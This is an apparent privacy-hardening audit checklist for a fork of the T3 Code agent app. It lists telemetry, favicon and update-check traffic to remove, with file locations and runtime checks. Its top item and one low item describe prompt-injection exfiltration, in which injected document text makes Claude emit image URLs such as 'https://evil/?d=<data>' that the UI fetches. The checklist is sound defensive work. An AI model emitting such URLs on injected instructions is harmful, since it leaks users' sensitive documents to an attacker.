# `viton` privacy hardening

Goal: T3 Code is used on sensitive financial documents (tax forms, account
statements). The only traffic allowed off the machine is Anthropic's API
(through the Claude Code CLI) and our own git remotes. Localhost and the
tailnet are fine.

Built from a read-only audit on 2026-12-13 at `ca5a62ab33` (base `v0.1.13`).
Line numbers are from that commit and will drift. Check items off here as they
land, with the commit, and add anything new you find. We no longer take
upstream releases, so fixes can change upstream files freely.

Severity: **H** high, **M** medium, **L** low, **I** info.

## High

- [x] **H: Remote markdown media loads on render (exfiltration channel).** A
      document with injected instructions can make Claude write
      `![](https://evil/?d=<data>)`, and the web UI fetches it automatically.
      `apps/web/src/components/ChatMarkdown.tsx:1755-1790` (`Direct` branch,
      plus the audio branch above it). Fix: placeholder with host and a
      **Load** button. Don't add a page-wide CSP: remote environments need
      http(s) image origins. _Done in `64dc675c6a` (2026-12-13)._
- [x] **H: Product analytics on by default.** Sends to `ingest.t3.codes` with
      a hard-coded PostHog key.
      `apps/server/src/telemetry/AnalyticsService.ts:72-76,147-160,274`,
      `Identify.ts` (`anonymous-id`), feedback delivery
      `apps/server/src/feedback/FeedbackStore.ts:208`. Fix: remove all of it.
      Keep the client analytics RPCs accepting calls and dropping them, so the
      App Store iOS app and app.t3.codes still work. _Done in `64dc675c6a`
      (2026-12-13). Takes effect on the VM only after a rebuild and restart._

## Medium

- [ ] **M: Egress guard (do this first among the mediums).** Add a
      deny-by-default allowlist dispatcher in `apps/server/src/outboundHttp.ts`
      (allow `api.anthropic.com`, loopback, the tailnet) that logs each refused
      host. It catches code paths the audit didn't trace. Check first whether
      Effect's `HttpClient` here uses fetch/undici or `node:http`; if
      `node:http`, also wrap the HTTP client layer in
      `apps/server/src/server.ts`.
- [ ] **M: Google favicon lookups leak the hosts of links in chat.**
      `packages/shared/src/favicon.ts:81` (`faviconUrlForOrigin`), used by
      `apps/web/src/components/chat/MarkdownExternalLink.tsx:25` and
      `RightPanelTabs.tsx:643`. Fix: return `null` and use a generic icon.
- [ ] **M: Direct `/favicon.ico` fetches from tool-visited origins.**
      `packages/shared/src/favicon.ts:3-11` (`faviconUrlForPage`, through
      `TimelineToolActivityIcon.tsx`). Fix: return `null`.
- [ ] **M: Remote model manifest from upstream `main`, hourly.**
      `apps/server/src/provider/ModelManifest.ts:28,257`. Confirmed: it has
      already run on the VM (`~/.t3/userdata/model-manifest.json`). Fix: use
      the bundled manifest only.
- [ ] **M: LiteLLM pricing fetch.** `apps/server/src/usage/UsageService.ts:72-75,307-309`
      (raw.githubusercontent.com, falling back to api.github.com). Confirmed
      it has run (`usage-model-rates.json`). Fix: disable it; we lose cost
      estimates only.
- [ ] **M: Provider latest-version checks.**
      `packages/provider-core/src/server/maintenanceResolver.ts:1505-1509`
      (registry.npmjs.org), `apps/server/src/provider/Drivers/ClaudeMaintenance.ts:21`
      (downloads.claude.ai), `CodexDriver.ts:106`,
      `packages/provider-fx/src/server/maintenance.ts:19`,
      `apps/server/src/provider/antigravityCliRelease.ts:4,43`. Unknown: are
      the checks automatic? Read `providerMaintenanceRunner.ts:298-372`. Fix:
      the lookups return `null`; update Claude by hand.
- [ ] **M: ACP registry fetch.**
      `packages/provider-acp-registry/src/server/AcpRegistrySupport.ts:53`
      (cdn.agentclientprotocol.com), wired at `apps/server/src/server.ts:830`.
      Unknown when it fires. Fix: disable it.
- [ ] **M: Claude CLI's own nonessential traffic.** Nothing sets
      `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC`. Fix (config only): add it
      under `env` in `~/.claude/settings.json` (VM and Windows).
- [ ] **M: Provider event logs hold raw prompts and file contents.**
      `apps/server/src/provider/EventNdjsonLogger.ts:30-34` (14 days, up to
      512 MiB), path set at `apps/server/src/config.ts:174`. Fix: about 1 day
      of retention, or an option to turn them off.
- [ ] **M: Plaintext state with loose modes.** `statev2.sqlite` is 0644 and
      `attachments/` is 0775 (the parent `userdata` is 0700). Fix: create
      both 0600/0700, use full-disk encryption, delete threads when done.
- [ ] **M: Old data copy readable by other users.**
      `~/.t3/userdata.pre-v0.1.13/` is 0775 and `~/.t3` is 0775. Fix:
      `chmod -R go-rwx ~/.t3`, then delete the backup once it's no longer
      needed. Ask the owner before deleting.

## Low

- [ ] **L: PR views still fetch injected GitHub-hosted images.** Images
      from `github.com`, `raw.githubusercontent.com` and
      `media.githubusercontent.com` in PR bodies are still fetched (by the
      server with the owner's GitHub credential; if that fails, the browser
      fetches them directly). An injected `raw.githubusercontent.com/<attacker>/…?d=<data>`
      therefore still goes out, though only to GitHub. Fix: gate these too,
      or allow only the PR's own repository.
- [ ] **L: Web-mode server binds all interfaces when no `--host` is given.**
      `apps/server/src/cli/config.ts:438-440` (host is `undefined`). Confirm
      what Effect's Node server does with `undefined`. Fix: default to
      `127.0.0.1`. The live service already passes `--host 127.0.0.1` behind
      Tailscale Serve.
- [ ] **L: `t3 triage` follows a remote playbook.**
      `apps/server/src/triage/triagePrompt.ts:37-39` and
      `.github/triage/PLAYBOOK.md`. Fix: delete the "Check for a newer
      playbook" step.
- [ ] **L: Reads the Claude OAuth token for usage and reset-credit lookups.**
      `apps/server/src/provider/claudeResetCredits.ts:199,214-218` calls
      `api.anthropic.com/api/oauth/usage` (an allowed domain). Optional:
      disable it.
- [ ] **L: `anonymous-id` is created even with telemetry off.**
      `apps/server/src/telemetry/Identify.ts:101-130`. The analytics removal
      covers this.
- [ ] **L: An Action is pinned to a tag, not a SHA.**
      `.github/workflows/viton-windows.yml` (`actions/upload-artifact@v7`).
      Fix: pin it to a SHA.
- [ ] **L: Dependency audit.** Run `pnpm audit --prod` (sends the dependency
      list to npm; needs the owner's OK) and look for packages with recent
      ownership changes.

## Info / config

- [ ] **I: Never create `.env`.** Copying `.env.example` would build in T3
      Connect (`relay.t3.codes`, Clerk, relay tracing):
      `apps/server/vite.config.ts:155-171`,
      `apps/server/src/cloud/publicConfig.ts:52-55,98-112`. Optional: a build
      check that fails when `.env` exists.
- [ ] **I: Service environment.** Add `DO_NOT_TRACK=1` and
      `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1` to
      `~/.config/systemd/user/t3code.service` and the Windows environment.
- [ ] **I: Mobile.** The App Store iOS app pulls over-the-air JS from
      `u.expo.dev` (`apps/mobile/app.config.ts:250-255`), and the fork can't
      change it. Avoid mobile for sensitive threads. The remote-image issue is
      also in `apps/mobile/src/features/threads/ThreadMarkdownImage.tsx` (see
      `VITON_MOBILE_BACKLOG.md`).
- No action needed:
  - Desktop auto-update is off for `-preview.` builds
    (`scripts/build-desktop-artifact.ts:2861-2865`).
  - Server self-update only runs on `t3 update`.
  - Auth is sound: DPoP, pairing, origin check on cookie auth
    (`apps/server/src/auth/EnvironmentAuth.ts:800-819`).
  - Opt-in integrations (text generators, cloud speech, Hugging Face,
    open-vsx, Linear, forges, Expo, OTLP export) stay unconfigured.

## Verify at runtime

- [ ] **VM, no install.** Watch the service's whole process tree, including
      the Claude CLI:

  ```bash
  cg=$(systemctl --user show -p ControlGroup --value t3code)
  while :; do
    for p in $(cat /sys/fs/cgroup$cg/cgroup.procs); do
      ss -tnpH state established | grep "pid=$p," ;
    done | awk '{print $4}' | grep -vE '^(127\.|\[::1\]|100\.)' | sort -u
    sleep 2
  done
  ```

- [ ] **Hostnames.** Run a logging proxy (e.g. `mitmdump`; installing it
      needs the owner's OK). Add `NODE_USE_ENV_PROXY=1` and
      `HTTPS_PROXY=http://127.0.0.1:8080` to the service. Chat, attach a
      file, open settings and the model picker, then idle for over an hour.
      Only `api.anthropic.com` should appear.
- [ ] **Browser.** DevTools Network with the filter
      `-domain:localhost -domain:*.ts.net`. A thread with a link and an image
      should show nothing external.
- [ ] **Windows desktop.** TCPView, or an outbound-block firewall rule for
      `T3 Code.exe` that allows only loopback and the tailnet.
